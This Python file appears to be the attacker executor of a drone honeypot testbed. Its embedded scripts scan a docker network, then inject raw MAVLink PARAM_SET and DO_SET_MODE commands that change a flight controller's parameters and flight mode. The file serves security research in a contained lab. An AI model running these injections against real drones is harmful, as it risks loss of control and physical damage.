"""Real-network action executor (BUILD-2).

Runs the attacker's registered actions as REAL traffic from a privileged attacker container
attached to the swarm's bootstrap-mgmt network — the SPIKE-validated path. The attack
packets actually traverse the docker network to the target companion's IP:port (proven by
pcap); `docker exec` is only how a process is launched INSIDE the attacker container, never a
localhost call inside a victim. Nothing here resolves roles or aliases — the attacker works
with the real hosts/ports it discovers by scanning.

Actions:
  drone_discovery     - scan bootstrap-mgmt for live hosts + open :3000/:5760
  fingerprint         - identify services on a discovered host (HTTP banner, MAVLink sysid)
  read_config         - GET :3000/config
  read_operational_info - GET :3000/telemetry/udp-destinations (real peer/endpoint intel)
  param_inject        - :5760 raw MAVLink PARAM_SET  (primary impact)
  flight_mode_inject  - :5760 raw MAVLink DO_SET_MODE (secondary impact)
"""
from __future__ import annotations

import json
import subprocess

MGMT_NET = "honeydrone-swarm_bootstrap-mgmt"
ATTACKER = "build2-attacker"
ATTACKER_IMAGE = "n1ckaleks/damn-vulnerable-drone-ground-control-station-lite:latest"
SUBNET_PREFIX = "10.31.250."


class NetworkExecutor:
    def __init__(self, attacker: str = ATTACKER):
        self.attacker = attacker
        self.attacker_ip: str | None = None

    # ---------- attacker container lifecycle ----------
    def ensure_attacker(self) -> str:
        exists = subprocess.run(["docker", "ps", "-q", "-f", f"name=^{self.attacker}$"],
                                capture_output=True, text=True).stdout.strip()
        if not exists:
            subprocess.run(["docker", "rm", "-f", self.attacker],
                           capture_output=True, text=True)
            subprocess.run(["docker", "run", "-d", "--name", self.attacker,
                            "--network", MGMT_NET, "--privileged",
                            "--entrypoint", "sleep", ATTACKER_IMAGE, "infinity"],
                           capture_output=True, text=True, timeout=60)
        r = subprocess.run(["docker", "inspect", "-f",
                            "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}",
                            self.attacker], capture_output=True, text=True)
        self.attacker_ip = r.stdout.strip()
        return self.attacker_ip

    def teardown(self) -> None:
        subprocess.run(["docker", "rm", "-f", self.attacker], capture_output=True, text=True)

    # ---------- post-hoc pcap (best-effort) ----------
    def start_capture(self) -> bool:
        has = subprocess.run(["docker", "exec", self.attacker, "sh", "-c", "command -v tcpdump"],
                             capture_output=True, text=True).stdout.strip()
        if not has:
            return False
        subprocess.run(["docker", "exec", "-d", self.attacker, "sh", "-c",
                        "tcpdump -i any -n -s0 -w /tmp/ep.pcap 'tcp port 5760 or tcp port 3000' "
                        ">/dev/null 2>&1"], capture_output=True, text=True)
        return True

    def stop_capture(self, dest: str) -> str | None:
        subprocess.run(["docker", "exec", self.attacker, "pkill", "-f", "tcpdump"],
                       capture_output=True, text=True)
        r = subprocess.run(["docker", "cp", f"{self.attacker}:/tmp/ep.pcap", dest],
                           capture_output=True, text=True)
        return dest if r.returncode == 0 else None

    # ---------- helpers ----------
    def _py(self, script: str, args: list[str], timeout: float = 40) -> str:
        r = subprocess.run(["docker", "exec", "-i", self.attacker, "python3", "-", *args],
                           input=script, capture_output=True, text=True, timeout=timeout)
        for line in reversed(r.stdout.splitlines()):
            if line.strip().startswith(("{", "[")):
                return line.strip()
        return r.stdout.strip() or ("ERR:" + r.stderr.strip()[:200])

    def _curl(self, url: str, method: str = "GET", data: str | None = None) -> tuple[str, str]:
        cmd = ["docker", "exec", self.attacker, "curl", "-s", "-m", "8",
               "-w", "\n%{http_code}"]
        if method == "POST":
            cmd += ["-X", "POST", "-H", "Content-Type: application/json"]
        if data is not None:
            cmd += ["-d", data]
        cmd.append(url)
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
        out = r.stdout.rsplit("\n", 1)
        body = out[0] if len(out) == 2 else r.stdout
        code = out[1] if len(out) == 2 else "000"
        return body, code

    # ---------- actions (real network) ----------
    def drone_discovery(self) -> dict:
        script = (
            "import socket, json\n"
            f"pre='{SUBNET_PREFIX}'\n"
            "hosts=[]\n"
            "for i in range(1,21):\n"
            "  ip=pre+str(i); ports=[]\n"
            "  for p in (3000,5760):\n"
            "    s=socket.socket(); s.settimeout(0.4)\n"
            "    try:\n"
            "      s.connect((ip,p)); ports.append(p)\n"
            "    except Exception: pass\n"
            "    s.close()\n"
            "  if ports: hosts.append({'ip':ip,'open_ports':ports})\n"
            "print(json.dumps({'hosts':hosts}))\n")
        return json.loads(self._py(script, []))

    def fingerprint(self, ip: str) -> dict:
        out = {"ip": ip, "http": None, "mavlink": None}
        body, code = self._curl(f"http://{ip}:3000/config")
        if code == "200":
            out["http"] = {"port": 3000, "status": code, "service": "companion-webapp"}
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n"
            "ip=sys.argv[1]\n"
            "res={'port':5760,'reachable':False,'sysids':[]}\n"
            "try:\n"
            "  m=mavutil.mavlink_connection('tcp:%s:5760'%ip)\n"
            "  t=time.time(); seen=set()\n"
            "  while time.time()-t<6:\n"
            "    hb=m.recv_match(type='HEARTBEAT',blocking=True,timeout=2)\n"
            "    if hb: seen.add(hb.get_srcSystem()); res['reachable']=True\n"
            "  res['sysids']=sorted(seen)\n"
            "except Exception as e: res['err']=str(e)[:80]\n"
            "print(json.dumps(res))\n")
        out["mavlink"] = json.loads(self._py(script, [ip], timeout=20))
        return out

    def read_config(self, ip: str) -> dict:
        body, code = self._curl(f"http://{ip}:3000/config")
        try:
            cfg = json.loads(body)
        except Exception:
            cfg = {}
        return {"ip": ip, "http_status": code, "config": cfg}

    def read_operational_info(self, ip: str) -> dict:
        # Real operational intel: peer/endpoint destinations the companion forwards to. Kept as
        # discovered (only the attacker's own container IP would be noise); these ARE the trail.
        body, code = self._curl(f"http://{ip}:3000/telemetry/udp-destinations")
        try:
            dests = json.loads(body)
        except Exception:
            dests = []
        return {"ip": ip, "http_status": code, "destinations": dests}

    def enumerate_parameters(self, ip: str, limit: int = 20) -> dict:
        """Real recon: pull a sample of the control interface's actual parameters (name+value)
        via MAVLink PARAM_REQUEST_LIST on :5760. The attacker learns valid parameter names from
        the target itself — no hand-feeding."""
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n"
            "ip,limit=sys.argv[1],int(sys.argv[2])\n"
            "m=mavutil.mavlink_connection('tcp:%s:5760'%ip, source_system=250)\n"
            "tgt=None; t=time.time()\n"
            "while time.time()-t<10:\n"
            "  hb=m.recv_match(type='HEARTBEAT',blocking=True,timeout=2)\n"
            "  if hb and hb.get_srcSystem() not in (255,0): tgt=hb.get_srcSystem(); break\n"
            "if tgt is None: print(json.dumps({'ip':ip,'params':[],'reason':'no FC'})); sys.exit()\n"
            "m.mav.param_request_list_send(tgt,1)\n"
            "seen={}; t=time.time()\n"
            "while time.time()-t<6 and len(seen)<limit:\n"
            "  pv=m.recv_match(type='PARAM_VALUE',blocking=True,timeout=2)\n"
            "  if pv:\n"
            "    n=pv.param_id.strip('\\x00')\n"
            "    if n and n not in seen: seen[n]=round(float(pv.param_value),3)\n"
            "params=[{'name':k,'value':v} for k,v in list(seen.items())[:limit]]\n"
            "print(json.dumps({'ip':ip,'param_count_sampled':len(params),'params':params}))\n")
        return json.loads(self._py(script, [ip, str(limit)], timeout=35))

    def param_inject(self, ip: str, param: str, value: float) -> dict:
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n"
            "ip,param,value=sys.argv[1],sys.argv[2],float(sys.argv[3])\n"
            "m=mavutil.mavlink_connection('tcp:%s:5760'%ip, source_system=250)\n"
            "tgt=None; t=time.time()\n"
            "while time.time()-t<12:\n"
            "  hb=m.recv_match(type='HEARTBEAT',blocking=True,timeout=2)\n"
            "  if hb and hb.get_srcSystem() not in (255,0): tgt=hb.get_srcSystem(); break\n"
            "if tgt is None: print(json.dumps({'sent':False,'reason':'no FC heartbeat'})); sys.exit()\n"
            "m.mav.param_set_send(tgt,1,param.encode(),value,mavutil.mavlink.MAV_PARAM_TYPE_REAL32)\n"
            "ack=None; t=time.time()\n"
            "while time.time()-t<6:\n"
            "  pv=m.recv_match(type='PARAM_VALUE',blocking=True,timeout=2)\n"
            "  if pv and pv.param_id.strip('\\x00')==param: ack=pv.param_value; break\n"
            "print(json.dumps({'sent':True,'target_sysid':tgt,'param':param,'requested':value,'ack_value':ack}))\n")
        return json.loads(self._py(script, [ip, param, str(value)], timeout=40))

    def flight_mode_inject(self, ip: str, custom_mode: int) -> dict:
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n"
            "ip,mode=sys.argv[1],int(sys.argv[2])\n"
            "m=mavutil.mavlink_connection('tcp:%s:5760'%ip, source_system=250)\n"
            "tgt=None; t=time.time()\n"
            "while time.time()-t<12:\n"
            "  hb=m.recv_match(type='HEARTBEAT',blocking=True,timeout=2)\n"
            "  if hb and hb.get_srcSystem() not in (255,0): tgt=hb.get_srcSystem(); break\n"
            "if tgt is None: print(json.dumps({'sent':False,'reason':'no FC heartbeat'})); sys.exit()\n"
            "m.mav.command_long_send(tgt,1,mavutil.mavlink.MAV_CMD_DO_SET_MODE,0,"
            "mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,mode,0,0,0,0,0)\n"
            "res=None; t=time.time()\n"
            "while time.time()-t<6:\n"
            "  c=m.recv_match(type='COMMAND_ACK',blocking=True,timeout=2)\n"
            "  if c and c.command==mavutil.mavlink.MAV_CMD_DO_SET_MODE: res=c.result; break\n"
            "print(json.dumps({'sent':True,'target_sysid':tgt,'requested_mode':mode,'command_ack':res}))\n")
        return json.loads(self._py(script, [ip, str(custom_mode)], timeout=30))
